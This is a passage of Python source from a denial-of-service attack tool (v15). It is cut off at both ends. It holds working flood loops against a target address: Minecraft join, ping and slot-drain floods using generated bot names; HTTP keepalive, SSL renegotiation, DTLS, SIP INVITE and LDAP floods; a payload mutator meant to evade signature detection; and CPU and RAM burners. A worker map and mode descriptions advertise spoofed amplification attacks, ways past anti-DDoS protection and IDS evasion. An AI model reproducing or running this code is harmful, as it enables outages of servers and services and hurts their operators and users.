    "NebulaCraft","GalaxyMine","CosmosBuilder","AstroMiner","OrbitalStrike",
    "LunarBase","MartianCraft","SaturnRings","JupiterCore","MercuryFlash",
    "VenusCraft","UranusOre","NeptuneMine","PlutoExile","CeresBuilder",
    "NightshadeX","CrimsonBlade","SilverArrow","GoldenRatio","IronWarden",
    "StoneKeeper","WoodCutter","LeafRunner","RootDigger","SeedPlanter",
    "BoneBreaker","FleshMender","SoulKeeper","MindWarden","HeartGuard",
    "EyeOfEnd","HandOfFate","VoiceOfWild","FeetOfWind","FingerOfDoom",
    "ShadowStep","TwilightRift","DawnBreaker","DuskWatcher","MidnightRun",
]

# ── MC name engine (v15) ────────────────────────────────────────────────────
_MC_UNLIMITED    = False          # GUI toggle: unlimited random name mode
_MC_NAMES_USED   = set()          # tracks word+number combos already emitted
_MC_NAME_LOCK    = threading.Lock()

_MC_VALID_CHARS  = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")

def _mc_valid_name(n:str)->bool:
    """Return True if name is valid for Minecraft: 3-16 chars, [a-zA-Z0-9_] only."""
    return 3<=len(n)<=16 and all(c in _MC_VALID_CHARS for c in n)

def _mc_gen_random_name()->str:
    """Generate a fully random valid MC name, length 6-12."""
    chars=list("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")
    length=random.randint(6,12)
    # first char must not be digit (many servers ban digit-first names)
    first=random.choice(list("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_"))
    rest=[random.choice(chars) for _ in range(length-1)]
    return first+"".join(rest)
_MC_CHAT_MSGS=[
    "hi","hello","lol","gg","ez","rekt","noob","admin?","lag","help",
    "anyone here?","hello??","is this thing on","greetings","sup","yo",
    "where am i","what server is this","anyone on?","test","testing 123",
    "can someone help me","how do i get wood","whats ur texture pack",
    "this server is laggy","are you human","beep boop","hello world",
    "i love minecraft","creepers are scary","diamonds!!!","found a cave",
    "PVP on?","how do i craft","server info?","whats the ip","rules?",
    "mods?","staff online?","ban appeal?","unban me pls","im new here",
    "how do i join a faction","whats the seed","free items?","giveaway?",
]

def _mc_vi(val):
    out=bytearray()
    while True:
        part=val&0x7F; val>>=7
        if val: out.append(part|0x80)
        else: out.append(part); break
    return bytes(out)
def _mc_str(s): enc=s.encode(); return _mc_vi(len(enc))+enc
def _mc_pkt(pid,payload): data=_mc_vi(pid)+payload; return _mc_vi(len(data))+data
def _mc_hs(host,port,state=2,proto=None):
    if proto is None: proto=random.choice(_MC_PROTOS)
    return _mc_pkt(0x00,_mc_vi(proto)+_mc_str(host)+struct.pack("!H",port)+_mc_vi(state))
def _mc_login(name,proto=None):
    if proto is None: proto=random.choice(_MC_PROTOS)
    extra=(b'\x00' if proto>=761 else b'\x00\x00' if proto>=760 else b'')
    return _mc_pkt(0x00,_mc_str(name)+extra)
def _mc_status_req(): return _mc_pkt(0x00,b"")
def _mc_ping_req():   return _mc_pkt(0x01,struct.pack("!q",int(time.time()*1000)))
def _mc_legacy():
    channel="MC|PingHost".encode("utf-16-be"); host="localhost".encode("utf-16-be")
    data=struct.pack(">b",74)+struct.pack(">h",len("localhost"))+host+struct.pack(">i",25565)
    return(b'\xfe\x01\xfa'+struct.pack(">h",len("MC|PingHost"))+channel+struct.pack(">h",len(data))+data)
def _mc_rand_name(pool: list | None = None)->str:
    """
    Name generator — three tiers:
      1. Custom pool (from loaded .txt file) — pop randomly until empty
      2. Base pool mode (unlimited OFF): word + random number, up to 16 chars
         - 400 base names × numbers 0-999 = 400,000 unique combos tracked
         - once a combo is used it's not repeated until all are exhausted
         - when ALL combos used: reset and start over
      3. Unlimited mode (unlimited ON): same as above, but once all word+number
         combos are used (or immediately if toggled) generates fully random
         valid MC names like "7_segsoeot32" style — infinite, all unique,
         all pass MC name validation (3-16 chars, [a-zA-Z0-9_] only)
    """
    global _MC_NAMES_USED
    # tier 1: custom pool
    if pool:
        try:
            with _MC_NAME_LOCK:
                if pool: return pool.pop(random.randrange(len(pool)))
        except Exception: pass

    if _MC_UNLIMITED:
        # tier 3: unlimited random mode — just generate valid random names
        for _ in range(50):
            n = _mc_gen_random_name()
            if _mc_valid_name(n): return n
        return _mc_gen_random_name()

    # tier 2: word + number combos, tracked for uniqueness
    max_combos = len(_MC_NAMES) * 1000   # 400 × 1000 = 400,000 slots
    with _MC_NAME_LOCK:
        if len(_MC_NAMES_USED) >= max_combos:
            _MC_NAMES_USED.clear()       # all combos used — reset cycle
        for _ in range(200):             # up to 200 attempts to find unused
            base = random.choice(_MC_NAMES)
            num  = random.randint(0, 999)
            candidate = f"{base}{num}"
            candidate = candidate[:16]   # enforce 16-char hard cap
            if not _mc_valid_name(candidate):
                # base itself may be 16 chars — just use base
                candidate = base[:16]
            key = candidate
            if key not in _MC_NAMES_USED:
                _MC_NAMES_USED.add(key)
                return candidate
        # fallback: just return any valid name
        return random.choice(_MC_NAMES)[:16]

_mc_name_pool_lock = threading.Lock()   # kept for backward compat

def _mc_make_chat_pkt(msg: str) -> bytes:
    """Build a Play-state chat packet (0x01/0x02 depending on version — send both)."""
    encoded = _mc_str(msg)
    return _mc_pkt(0x01, encoded) + _mc_pkt(0x02, encoded)

def _mc_resource_pack_pkt() -> bytes:
    """Fake resource-pack accept — wastes server thread waiting for download."""
    # packet 0x17 (pre-1.20) / 0x40 (1.20+): send status=0 (accepted)
    url   = _mc_str("http://" + "".join(random.choices(string.ascii_lowercase, k=12)) + ".com/pack.zip")
    hsh   = _mc_str(hashlib.sha1(os.urandom(16)).hexdigest())
    p1    = _mc_pkt(0x17, url + hsh + b'\x01')
    p2    = _mc_pkt(0x40, url + hsh + b'\x01')
    return p1 + p2

def _mc_join_loop(dst_ip,dp,stop,hold_ms=500):
    hold_s=hold_ms/1000.0; n=0
    while not stop.is_set():
        proto=random.choice(_MC_PROTOS); name=_mc_rand_name()
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1); s.settimeout(3.0)
            s.connect((dst_ip,dp)); hs=_mc_hs(dst_ip,dp,2,proto); login=_mc_login(name,proto)
            s.sendall(hs+login); _inc(s=1,b=len(hs)+len(login))
            try:
                s.settimeout(max(hold_s,0.2)); rx=0
                while rx<4096:
                    chunk=s.recv(1024)
                    if not chunk: break
                    rx+=len(chunk)
            except: pass
            if hold_s>0 and not stop.is_set(): time.sleep(hold_s)
        except OSError: _inc(d=1); time.sleep(0.002)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _mc_ping_loop(dst_ip,dp,stop):
    n=0
    while not stop.is_set():
        proto=random.choice(_MC_PROTOS)
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1); s.settimeout(3.0)
            s.connect((dst_ip,dp)); hs=_mc_hs(dst_ip,dp,1,proto)
            s.sendall(hs+_mc_status_req()+_mc_ping_req()); _inc(s=1,b=50)
            try: s.settimeout(0.5); s.recv(4096)
            except: pass
        except OSError: _inc(d=1); time.sleep(0.002)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _mc_drain_loop(dst_ip,dp,stop,conns=200):
    pool=[]; lock=threading.Lock()
    def _one():
        proto=random.choice(_MC_PROTOS); name=_mc_rand_name()
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1); s.settimeout(3.0)
            s.connect((dst_ip,dp)); hs=_mc_hs(dst_ip,dp,2,proto); login=_mc_login(name,proto)
            s.sendall(hs+login)
            try: s.settimeout(0.1); s.recv(256)
            except: pass
            s.settimeout(None); _inc(s=1,b=len(hs)+len(login)); return s
        except Exception: _inc(d=1); return None
    for _ in range(conns):
        if stop.is_set(): break
        s=_one()
        if s:
            with lock: pool.append(s)
    while not stop.is_set():
        dead=[]
        with lock:
            for s in pool:
                try: s.send(b'')
                except: dead.append(s)
        for s in dead:
            try: s.close()
            except: pass
            with lock:
                try: pool.remove(s)
                except: pass
            if not stop.is_set():
                ns=_one()
                if ns:
                    with lock: pool.append(ns)
        time.sleep(2.0)
    with lock:
        for s in pool:
            try: s.close()
            except: pass
    _flush()

def _mc_legacy_loop(dst_ip,dp,stop):
    pkt=_mc_legacy(); n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(3.0)
            s.connect((dst_ip,dp)); s.sendall(pkt); _inc(s=1,b=len(pkt))
            try: s.settimeout(0.3); s.recv(512)
            except: pass
        except OSError: _inc(d=1); time.sleep(0.003)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

# ── v15: NEW L7 attack loops ─────────────────────────────────────────────────
def _keepalive_loop(dst_ip,dp,stop,max_socks=300):
    """HTTP keepalive exhaustion — holds connections open with pipelined requests."""
    socks=[]; lock=threading.Lock()
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.settimeout(10.0); s.connect((dst_ip,dp))
            req=(b"GET / HTTP/1.1\r\nHost: "+dst_ip.encode()+
                 b"\r\nConnection: keep-alive\r\nKeep-Alive: timeout=300, max=99999\r\n"
                 b"Accept: */*\r\n\r\n")
            s.sendall(req); _inc(s=1,b=len(req)); return s
        except: _inc(d=1); return None
    while len(socks)<min(max_socks,64) and not stop.is_set():
        s=_open()
        if s:
            with lock: socks.append(s)
    n=0
    while not stop.is_set():
        with lock: dead=[]
        for s in list(socks):
            try:
                # pipeline another request to keep the socket alive
                req=(b"GET /keepalive HTTP/1.1\r\nHost: "+dst_ip.encode()+
                     b"\r\nConnection: keep-alive\r\n\r\n")
                s.send(req); _inc(s=1,b=len(req))
            except:
                dead.append(s)
        with lock:
            for s in dead:
                socks.remove(s)
                try: s.close()
                except: pass
                if not stop.is_set():
                    ns=_open()
                    if ns: socks.append(ns)
        n+=1
        if n>=64: _flush(); n=0
        time.sleep(0.5)
    with lock:
        for s in socks:
            try: s.close()
            except: pass
    _flush()

def _sslreneg_loop(dst_ip,dp,stop):
    """SSL renegotiation exhaustion — burns CPU per renegotiation on server."""
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    n=0
    while not stop.is_set():
        try:
            raw=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            raw.settimeout(8.0); raw.connect((dst_ip,dp if dp!=80 else 443))
            with ctx.wrap_socket(raw,server_hostname=dst_ip) as s:
                _inc(s=1)
                for _ in range(random.randint(5,20)):
                    if stop.is_set(): break
                    try:
                        s.do_handshake()   # renegotiate — burns server CPU
                        _inc(s=1)
                        time.sleep(0.05)
                    except ssl.SSLError: break
        except Exception: _inc(d=1); time.sleep(0.01)
        n+=1
        if n>=32: _flush(); n=0
    _flush()

def _dtls_loop(dst_ip,dp,stop):
    """DTLS ClientHello flood — exhausts DTLS server state machines."""
    # Build a minimal DTLS 1.2 ClientHello
    def _dtls_hello():
        rnd=os.urandom(32); session=b''
        cookie=b''; ciphers=struct.pack("!H",0x002f)  # TLS_RSA_WITH_AES_128_CBC_SHA
        compr=b'\x01\x00'
        body=(b'\xfe\xfd'   # DTLS 1.2
              +rnd+bytes([len(session)])+session
              +bytes([len(cookie)])+cookie
              +struct.pack("!H",len(ciphers))+ciphers
              +compr)
        hshake=(b'\x01'+struct.pack("!I",len(body))[1:]+
                struct.pack("!HH",0,0)+struct.pack("!I",len(body))[1:]+body)
        epoch=0; seq=random.randint(0,0xFFFF)
        hdr=struct.pack("!BHH3sHH",0x16,0xfeff,epoch,
                        seq.to_bytes(3,'big'),len(hshake),len(hshake))
        return hdr+hshake
    socks=[socket.socket(socket.AF_INET,socket.SOCK_DGRAM) for _ in range(8)]
    dst=(dst_ip,dp if dp!=80 else 443); n=0
    while not stop.is_set():
        pkt=_dtls_hello()
        for s in socks:
            try: s.sendto(pkt,dst); _inc(s=1,b=len(pkt))
            except: _inc(d=1)
        n+=1
        if n>=256: _flush(); n=0
    _flush()
    for s in socks:
        try: s.close()
        except: pass

def _sip_loop(dst_ip,dp,stop):
    """SIP INVITE flood — exhausts VoIP servers on port 5060."""
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    dst=(dst_ip,dp if dp!=80 else 5060); n=0
    def _invite():
        cid="".join(random.choices(string.ascii_lowercase+string.digits,k=20))
        tag="".join(random.choices(string.ascii_lowercase+string.digits,k=8))
        branch="z9hG4bK"+hashlib.md5(os.urandom(4)).hexdigest()[:10]
        return (f"INVITE sip:target@{dst_ip} SIP/2.0\r\n"
                f"Via: SIP/2.0/UDP {rand_ip()}:5060;branch={branch}\r\n"
                f"From: <sip:attacker@{rand_ip()}>;tag={tag}\r\n"
                f"To: <sip:target@{dst_ip}>\r\n"
                f"Call-ID: {cid}@{rand_ip()}\r\n"
                f"CSeq: 1 INVITE\r\nContact: <sip:attacker@{rand_ip()}:5060>\r\n"
                f"Content-Length: 0\r\n\r\n").encode()
    while not stop.is_set():
        try:
            pkt=_invite(); s.sendto(pkt,dst); _inc(s=1,b=len(pkt))
        except: _inc(d=1)
        n+=1
        if n>=512: _flush(); n=0
    _flush()
    try: s.close()
    except: pass

def _ldap_loop(dst_ip,dp,stop):
    """LDAP bind flood — exhausts LDAP server connection pool on port 389."""
    n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.settimeout(5.0); s.connect((dst_ip,dp if dp!=80 else 389))
            # Simple bind request (anonymous)
            bind=POOL.ldap_searchreq()
            s.sendall(bind); _inc(s=1,b=len(bind))
            try: s.settimeout(0.2); s.recv(512)
            except: pass
        except OSError: _inc(d=1); time.sleep(0.005)
        finally:
            try: s.close()
            except: pass
        n+=1
        if n>=256: _flush(); n=0
    _flush()

# ── v15: Payload mutator engine ──────────────────────────────────────────────
def _mutate_payload(pl:bytes)->bytes:
    """Scramble payload bytes using a random mutation mode — kills sig detection."""
    if not MUTATE_ENABLED or len(pl)<4: return pl
    mode=random.choice(MUTATE_MODES)
    b=bytearray(pl)
    if mode=="xor":
        k=random.randint(1,255)
        for i in range(len(b)): b[i]^=k
    elif mode=="rotl":
        n=random.randint(1,7)
        for i in range(len(b)): b[i]=((b[i]<<n)|(b[i]>>(8-n)))&0xFF
    elif mode=="rotr":
        n=random.randint(1,7)
        for i in range(len(b)): b[i]=((b[i]>>n)|(b[i]<<(8-n)))&0xFF
    elif mode=="polyxor":
        for i in range(len(b)): b[i]^=(i*31+7)&0xFF
    elif mode=="shuffle_tail":
        split=max(4,len(b)-random.randint(8,32))
        tail=list(b[split:]); random.shuffle(tail); b[split:]=tail
    elif mode=="nop_prefix":
        nop_len=random.randint(1,min(16,len(b)//4))
        b[:nop_len]=[0x90]*nop_len   # NOP sled prefix
    return bytes(b)

def _mc_syn_loop(dst_ip,dp,stop): _raw_loop(lambda d,p: _pf_syn(d,dp),dst_ip,dp,stop)

def _cpu_burn_w(stop_ev):
    signal.signal(signal.SIGINT,signal.SIG_IGN)
    while not stop_ev.is_set():
        x=1
        for i in range(300_000): x=(x*6364136223846793005+1442695040888963407)%(2**64); x^=i

def _ram_bomb_w(stop_ev,target_pct=99):
    signal.signal(signal.SIGINT,signal.SIG_IGN)
    slab_size=256*1024*1024; slabs=[]; touch=4096
    def _ram_pct():
        if _PSUTIL:
            try: return psutil.virtual_memory().percent
            except: pass
        try:
            info={}
            for ln in open("/proc/meminfo"):
                k,v=ln.split(":",1); info[k.strip()]=int(v.split()[0])
            total=info.get("MemTotal",1); avail=info.get("MemAvailable",total)
            return (total-avail)/total*100.0
        except: return 0.0
    while not stop_ev.is_set():
        if _ram_pct()>=target_pct: stop_ev.wait(2.0); continue
        try:
            slab=bytearray(slab_size); mv=memoryview(slab)
            for off in range(0,slab_size,touch): mv[off]=0xFF
            slabs.append(slab)
        except MemoryError: stop_ev.wait(5.0)
        except Exception: break
    del slabs

# ══════════════════════════════════════════════════════════════════════════════
#  WORKER MAP
# ══════════════════════════════════════════════════════════════════════════════
_WORKER_MAP={
    "syn":      lambda d,p,s,**k: _raw_loop(_pf_syn,d,p,s),
    "wsyn":     lambda d,p,s,**k: _raw_loop(_pf_wsyn,d,p,s),
    "ack":      lambda d,p,s,**k: _raw_loop(_pf_ack,d,p,s),
    "rst":      lambda d,p,s,**k: _raw_loop(_pf_rst,d,p,s),
    "fin":      lambda d,p,s,**k: _raw_loop(_pf_fin,d,p,s),
    "xmas":     lambda d,p,s,**k: _raw_loop(_pf_xmas,d,p,s),
    "null":     lambda d,p,s,**k: _raw_loop(_pf_null,d,p,s),
    "ecn":      lambda d,p,s,**k: _raw_loop(_pf_ecn,d,p,s),
    "urg":      lambda d,p,s,**k: _raw_loop(_pf_urg,d,p,s),
    "mimic":    lambda d,p,s,**k: _raw_loop(_pf_mimic,d,p,s),
    "zerowin":  lambda d,p,s,**k: _raw_loop(_pf_zerowin,d,p,s),
    "land":     lambda d,p,s,**k: _raw_loop(_pf_land,d,p,s),
    "mtcp":     lambda d,p,s,**k: _raw_loop(_pf_mtcp,d,p,s),
    "udp":      lambda d,p,s,**k: _raw_loop(lambda dst,dp: _pf_udp(dst,dp,k.get("psz",1400)),d,p,s),
    "udpmax":   lambda d,p,s,**k: _raw_loop(_pf_udpmax,d,p,s),
    "uswp":     lambda d,p,s,**k: _raw_loop(_pf_uswp,d,p,s),
    "udns":     lambda d,p,s,**k: _raw_loop(_pf_udns,d,53,s),
    "untp":     lambda d,p,s,**k: _raw_loop(_pf_untp,d,123,s),
    "quic":     lambda d,p,s,**k: _raw_loop(_pf_quic,d,p,s),
    "udp_direct":lambda d,p,s,**k: _udp_direct_loop(d,p,k.get("psz",1400),s),
    "icmp":     lambda d,p,s,**k: _raw_loop(_pf_icmp,d,p,s),
    "icmx":     lambda d,p,s,**k: _raw_loop(_pf_icmx,d,p,s),
    "icmr":     lambda d,p,s,**k: _raw_loop(_pf_icmr,d,p,s),
    "adns":     lambda d,p,s,**k: _amp_loop(_amp_dns,d,_DNS_REF,s),
    "antp":     lambda d,p,s,**k: _amp_loop(_amp_ntp,d,_NTP_REF,s),
    "amc":      lambda d,p,s,**k: _amp_loop(_amp_mc,d,_DNS_REF,s),
    "achg":     lambda d,p,s,**k: _amp_loop(_amp_chg,d,_DNS_REF,s),
    "assdp":    lambda d,p,s,**k: _amp_loop(_amp_ssdp,d,_DNS_REF,s),
    "asnmp":    lambda d,p,s,**k: _amp_loop(_amp_snmp,d,_DNS_REF,s),
    "acldap":   lambda d,p,s,**k: _amp_loop(_amp_cldap,d,_DNS_REF,s),
    "slow":     lambda d,p,s,**k: _slowloris_loop(d,p,s),
    "rudy":     lambda d,p,s,**k: _rudy_loop(d,p,s),
    "http":     lambda d,p,s,**k: _tcp_flood_loop(d,p,k.get("psz",1400),True,s,32),
    "tcp_raw":  lambda d,p,s,**k: _tcp_flood_loop(d,p,k.get("psz",1400),False,s,64),
    "tls":      lambda d,p,s,**k: _tls_loop(d,p if p!=80 else 443,s),
    "h2":       lambda d,p,s,**k: _http2_loop(d,p if p!=80 else 443,s),
    "ws":       lambda d,p,s,**k: _ws_loop(d,p,s),
    "mcjoin2":  lambda d,p,s,**k: _mc_join_loop(d,p if p!=80 else 25565,s,k.get("mc_hold",500)),
    "mcping2":  lambda d,p,s,**k: _mc_ping_loop(d,p if p!=80 else 25565,s),
    "mcdrain":  lambda d,p,s,**k: _mc_drain_loop(d,p if p!=80 else 25565,s,k.get("mc_conns",200)),
    "mcsyn":    lambda d,p,s,**k: _mc_syn_loop(d,p if p!=80 else 25565,s),
    "mclegacy": lambda d,p,s,**k: _mc_legacy_loop(d,p if p!=80 else 25565,s),
    # ── v15: NEW TCP ──────────────────────────────────────────────────────────
    "wscale":   lambda d,p,s,**k: _raw_loop(_pf_wscale,d,p,s),
    "synrst":   lambda d,p,s,**k: _raw_loop(_pf_synrst,d,p,s),
    "synfin":   lambda d,p,s,**k: _raw_loop(_pf_synfin,d,p,s),
    "allflags": lambda d,p,s,**k: _raw_loop(_pf_allflags,d,p,s),
    "bgprst":   lambda d,p,s,**k: _raw_loop(_pf_bgprst,d,179,s),
    # ── v15: NEW UDP ──────────────────────────────────────────────────────────
    "udnsany":  lambda d,p,s,**k: _raw_loop(_pf_udnsany,d,53,s),
    "quicvn":   lambda d,p,s,**k: _raw_loop(_pf_quicvn,d,p,s),
    "udpfrag":  lambda d,p,s,**k: _raw_loop(_pf_udpfrag,d,p,s),
    "gre":      lambda d,p,s,**k: _raw_loop(_pf_gre,d,p,s),
    "vxlan":    lambda d,p,s,**k: _raw_loop(_pf_vxlan,d,4789,s),
    # ── v15: NEW ICMP ─────────────────────────────────────────────────────────
    "icmte":    lambda d,p,s,**k: _raw_loop(_pf_icmte,d,p,s),
    "icmun":    lambda d,p,s,**k: _raw_loop(_pf_icmun,d,p,s),
    # ── v15: NEW AMP ──────────────────────────────────────────────────────────
    "ardp":     lambda d,p,s,**k: _amp_loop(_amp_rdp,d,_RDP_REF,s),
    "aplex":    lambda d,p,s,**k: _amp_loop(_amp_plex,d,_PLEX_REF,s),
    "acoap":    lambda d,p,s,**k: _amp_loop(_amp_coap,d,_COAP_REF,s),
    "amdns":    lambda d,p,s,**k: _amp_loop(_amp_mdns,d,_MDNS_REF,s),
    "awsd":     lambda d,p,s,**k: _amp_loop(_amp_wsd,d,_WSD_REF,s),
    "anfs":     lambda d,p,s,**k: _amp_loop(_amp_nfs,d,_NFS_REF,s),
    "adnsany":  lambda d,p,s,**k: _amp_loop(_amp_dnsany,d,_DNS_REF,s),
    # ── v15: NEW L7 ───────────────────────────────────────────────────────────
    "keepalive":lambda d,p,s,**k: _keepalive_loop(d,p,s),
    "sslreneg": lambda d,p,s,**k: _sslreneg_loop(d,p,s),
    "dtls":     lambda d,p,s,**k: _dtls_loop(d,p,s),
    "sip":      lambda d,p,s,**k: _sip_loop(d,p,s),
    "ldap":     lambda d,p,s,**k: _ldap_loop(d,p,s),
}

_COMBOS={
    "tcp":      ["syn","ack","rst"],
    "both":     ["syn","udp"],
    "l3":       ["syn","udp","icmp"],
    "l7":       ["slow","rudy","http"],
    "amp":      ["adns","antp"],
    "ampall":   ["adns","antp","amc","achg","assdp","asnmp","acldap",
                 "ardp","aplex","acoap","amdns","awsd","anfs","adnsany"],
    "blitz":    ["syn","wsyn","ack","rst","udp","icmp","adns","antp"],
    "blitz2":   ["syn","wsyn","wscale","synrst","synfin","allflags",
                 "udp","udpmax","udpfrag","gre","vxlan","quicvn",
                 "icmp","icmx","icmte","icmun",
                 "adns","antp","amc","achg","ardp","aplex","acoap","awsd"],
    "mcblitz2": ["mcjoin2","mcping2","mcdrain","mcsyn","mclegacy"],
    "stealth":  ["mimic","synrst","synfin","udpfrag","gre","vxlan","quicvn"],
    "aws_crush":["udpmax","uswp","syn","wsyn","wscale","ack","rst","xmas","null","ecn","mimic",
                 "synrst","synfin","allflags","udns","untp","quic","udnsany","quicvn",
                 "udpfrag","gre","vxlan","icmp","icmr","icmte","icmun",
                 "adns","antp","amc","achg","assdp","asnmp","acldap",
                 "ardp","aplex","acoap","awsd","anfs","adnsany",
                 "slow","rudy","http","keepalive","tls","sslreneg","h2","ws","dtls","sip","ldap"],
    "bypass":   ["syn","wsyn","mtcp","udpmax","uswp","adns","antp","amc","assdp","asnmp","acldap"],
    "max":      list(_WORKER_MAP.keys()),
    "max_v10":  list(_WORKER_MAP.keys()),
    "max_v15":  list(_WORKER_MAP.keys()),
}

_MODE_DESC={
    "syn":"TCP SYN flood — exhausts half-open connection table",
    "wsyn":"SYN + MSS/SACK/TS options — bypasses SYN cookies",
    "ack":"ACK flood — wastes CPU on stateless ACK processing",
    "rst":"RST flood — tears down established connections",
    "fin":"FIN+ACK flood","xmas":"XMAS (FIN+PSH+URG) — crashes unpatched stacks",
    "null":"NULL flood — zero flags","ecn":"ECN confusion flood",
    "urg":"URG pointer flood","mimic":"HTTP-mimic SYN — tricks L4 filters",
    "zerowin":"Zero-window SYN — forces target probing loop",
    "land":"LAND attack — src==dst same port","mtcp":"Random mixed TCP flags",
    "udp":"UDP flood (1400B spoofed)","udpmax":"UDP max payload (65507B spoofed)",
    "uswp":"UDP port sweep — saturates conntrack",
    "udns":"UDP pseudo-DNS","untp":"UDP pseudo-NTP",
    "quic":"QUIC initial flood","udp_direct":"UDP direct (no root needed)",
    "icmp":"ICMP echo flood","icmx":"Oversized ICMP (Ping of Death variant)",
    "icmr":"ICMP redirect — poisons routing",
    "adns":"DNS amplification (up to 70×)","antp":"NTP MON_GETLIST (556× amp)",
    "amc":"Memcached amp (51000×)","achg":"CHARGEN amplification",
    "assdp":"SSDP amp","asnmp":"SNMP GetBulk (650× amp)","acldap":"CLDAP/LDAP amp (55×)",
    "slow":"Slowloris — holds HTTP connections open",
    "rudy":"RUDY — slow POST body holds server threads",
    "http":"HTTP flood (GET+POST)","tcp_raw":"TCP raw data burst",
    "tls":"TLS handshake flood","h2":"HTTP/2 RST_STREAM storm","ws":"WebSocket flood",
    "mcjoin2":"MC join flood — all 29 proto versions, UUID names, hold timer",
    "mcping2":"MC status flood — proto rotation, forces MOTD+JSON serialize",
    "mcdrain":"MC slot drain — holds live login sockets, exhausts player slots",
    "mcsyn":"MC raw SYN on port 25565 (requires root)","mclegacy":"MC 1.6 legacy ping",
    "mcblitz2":"MC apex — all 5 MC vectors simultaneously",
    "tcp":"SYN+ACK+RST","both":"SYN+UDP","l3":"SYN+UDP+ICMP","l7":"Slow+RUDY+HTTP",
    "amp":"DNS+NTP amp","ampall":"All 7 amplification vectors","blitz":"9 mixed L3 vectors",
    "aws_crush":"AWS-SCALE CRUSHER — 42 vectors. Saturates 1Tbps NIC.",
    "bypass":"ANTI-DDOS-PROTECTION — spoofed IP + amp overwhelms signature filters.",
    "stealth":"STEALTH — mimic+synrst+synfin+frag+gre+vxlan+quicvn — evades stateful inspection",
    "blitz2":"BLITZ2 — 24 vectors: all TCP+UDP+ICMP variants + 8 amp types",
    # v15 new vectors
    "wscale":"SYN + Window Scale — bypasses WS-aware SYN cookies",
    "synrst":"SYN+RST — confuses stateful tracking",
    "synfin":"SYN+FIN — confuses IDS/IPS rule engines",
    "allflags":"All TCP flags set (0x3F) — Christmas tree on steroids",
    "bgprst":"BGP RST injection port 179 — tears down router peering sessions",
    "udnsany":"DNS ANY query flood — higher amp ratio than A query",
    "quicvn":"QUIC Version Negotiation — forces renegotiation loop",
    "udpfrag":"Fragmented UDP — bypasses fragment-unaware ACLs",
    "gre":"GRE-encapsulated flood (proto 47) — bypasses L4 ACLs",
    "vxlan":"VXLAN-encapsulated flood (UDP 4789) — bypasses overlay-unaware defenses",
    "icmte":"ICMP Time Exceeded (type 11) — TTL manipulation flood",
    "icmun":"ICMP Destination Unreachable (type 3) — unreachable flood",
    "ardp":"RDP amplification (~86×) — Microsoft UDP",
    "aplex":"Plex amplification (~5300×) — PMSV2",
    "acoap":"CoAP multicast discovery (~34×)",
    "amdns":"mDNS amplification (multicast 224.0.0.251)",
    "awsd":"WS-Discovery amplification (~190×) — Windows/IoT",
    "anfs":"NFS portmapper amplification (port 111)",
    "adnsany":"DNS ANY amplification (~100×)",
    "keepalive":"HTTP keepalive exhaustion — holds connections with pipelining",
    "sslreneg":"SSL renegotiation exhaustion — burns CPU per reneg on server",
    "dtls":"DTLS ClientHello flood — exhausts DTLS state machines",
    "sip":"SIP INVITE flood — VoIP servers port 5060",
    "ldap":"LDAP bind flood — exhausts directory server pool port 389",
    "max":"ALL vectors — absolute maximum, requires root",
    "max_v10":"☠ MAX V10 — ALL vectors + 100% CPU + RAM + multiprocessing. No limits.",
    "max_v15":"☠ MAX V15 — ALL 79+ vectors + PID governor + watchdog. No limits.",
}

_TCP_MODES=["syn","wsyn","ack","rst","fin","xmas","null","ecn","urg","mimic","zerowin","land","mtcp",
            "wscale","synrst","synfin","allflags","bgprst"]
_UDP_MODES=["udp","udpmax","uswp","udns","untp","quic","udp_direct","udnsany","quicvn","udpfrag","gre","vxlan"]
_ICMP_MODES=["icmp","icmx","icmr","icmte","icmun"]
_AMP_MODES=["adns","antp","amc","achg","assdp","asnmp","acldap","ardp","aplex","acoap","amdns","awsd","anfs","adnsany"]
_L7_MODES=["slow","rudy","http","tcp_raw","tls","h2","ws","keepalive","sslreneg","dtls","sip","ldap"]
_MC_MODES=["mcjoin2","mcping2","mcdrain","mcsyn","mclegacy","mcblitz2"]
_COMBO_MODES=["tcp","both","l3","l7","amp","ampall","blitz","blitz2","stealth","aws_crush","bypass","max","max_v10","max_v15"]

_MODE_COLORS={}
for _m in _TCP_MODES:   _MODE_COLORS[_m]=RED_BRIGHT
for _m in _UDP_MODES:   _MODE_COLORS[_m]=BLUE
for _m in _ICMP_MODES:  _MODE_COLORS[_m]=CYAN
for _m in _AMP_MODES:   _MODE_COLORS[_m]=YELLOW
for _m in _L7_MODES:    _MODE_COLORS[_m]=PURPLE
for _m in _MC_MODES:    _MODE_COLORS[_m]=MC_GREEN
for _m in _COMBO_MODES: _MODE_COLORS[_m]=AMBER
_MODE_COLORS["aws_crush"]=NUKE_COL; _MODE_COLORS["bypass"]=PINK
_MODE_COLORS["max_v10"]=NUKE_COL; _MODE_COLORS["max"]=NUKE_COL

# ══════════════════════════════════════════════════════════════════════════════
#  PROCESS ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════
def _proc_entry(modes,dst_ip,port,n_threads,kwargs,stop_ev,mp_s,mp_b,mp_d,mp_ls,mp_lc,mp_lmin,mp_lmax):
